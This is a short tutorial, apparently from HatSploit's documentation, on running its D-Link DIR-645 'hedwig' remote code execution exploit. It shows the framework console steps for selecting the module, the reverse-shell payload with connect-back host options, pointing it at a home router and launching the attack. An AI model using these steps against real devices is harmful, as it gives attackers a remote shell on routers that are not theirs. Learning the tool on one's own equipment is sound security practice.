HatSploit has a lot of exploits for IoT devices like routers, for example `exploit/unix/dlink/hedwig_code_execution` - exploit for D-Link DIR-645 routers with firmware `<= 1.03` in `/hedwig.cgi`.

## Practising

First, we need to select this module in HatSploit and configure options.

```
(hsf)> use exploit/unix/dlink/hedwig_code_execution
[*] Using default payload linux/mipsle/shell_reverse_tcp...
(hsf: exploit: D-Link hedwig Remote Code Execution)> show options
 
Module Options (exploit/unix/dlink/hedwig_code_execution):
 
    Option     Value                             Required    Description                        
    ------     -----                             --------    -----------                        
    BLINDER    no                                no          Use Blinder instead of payload.    
    LHOST      0.0.0.0                           yes         Local host to listen on.           
    LPORT      8888                              yes         Local port to listen on.           
    PAYLOAD    linux/mipsle/shell_reverse_tcp    yes         Payload to use.                    
    RHOST                                        yes         Remote host.                       
    RPORT      80                                yes         Remote port.                       
 
 
Payload Options (linux/mipsle/shell_reverse_tcp):
 
    Option    Value           Required    Description           
    ------    -----           --------    -----------           
    CBHOST    192.168.1.95    yes         Connect-back host.    
    CBPORT    8888            yes         Connect-back port.    
 
(hsf: exploit: D-Link hedwig Remote Code Execution)> 
```

The module has `linux/mipsle/shell_reverse_tcp` payload pre-configured, so we do not need to set up it manually. Now we need to set our target, for me, it will be my home router - `192.168.1.1` on port `80`.

```
(hsf: exploit: D-Link hedwig Remote Code Execution)> set rhost 192.168.1.1
[i] RHOST ==> 192.168.1.1
(hsf: exploit: D-Link hedwig Remote Code Execution)> run
```